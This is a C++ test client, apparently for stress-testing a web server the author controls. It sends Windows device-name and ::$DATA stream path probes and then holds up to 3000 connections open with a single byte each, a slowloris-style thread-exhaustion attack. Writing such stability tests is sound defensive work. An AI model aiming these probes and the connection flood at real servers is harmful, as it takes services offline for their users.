// crash_client.cpp - C++17 server stability & thread exhaustion test
#include <chrono>
#include <iostream>
#include <string>
#include <thread>
#include <vector>
#include "net.hpp"

int main(int argc, char** argv) {
    const char* host = (argc > 1) ? argv[1] : "127.0.0.1";
    const char* port = (argc > 2) ? argv[2] : "8080";

    try {
        net::Runtime runtime;

        // 1. Windows special device/stream path probes
        const std::vector<std::string> win_probes = {
            "GET /CON HTTP/1.0\r\n\r\n",
            "GET /NUL HTTP/1.0\r\n\r\n",
            "GET /index.html::$DATA HTTP/1.0\r\n\r\n",
            "GET /%3a%3a$DATA HTTP/1.0\r\n\r\n"
        };
        for (const auto& req : win_probes) {
            try {
                net::Socket s = net::tcp_connect(host, port);
                net::send_all(s.get(), req.data(), req.size());
                char buf[256];
                net::recv_some(s.get(), buf, sizeof buf);
            } catch (...) {}
        }

        // 2. Hold-open connection flood (forces web_server to spawn thousands of detached threads)
        std::vector<net::Socket> held_sockets;
        held_sockets.reserve(3000);
        for (int i = 0; i < 3000; ++i) {
            try {
                net::Socket s = net::tcp_connect(host, port);
                // Send 1 byte so server thread stays inside read_head() loop
                net::send_all(s.get(), "G", 1);
                held_sockets.push_back(std::move(s));
            } catch (const std::exception& e) {
                std::cout << "Stopped at connection #" << i << ": " << e.what() << "\n";
                break;
            }
        }

        std::cout << "Held open " << held_sockets.size() << " concurrent connections.\n";
        std::this_thread::sleep_for(std::chrono::seconds(2));
    } catch (const std::exception& e) {
        std::cerr << "Client error: " << e.what() << "\n";
    }
    return 0;
}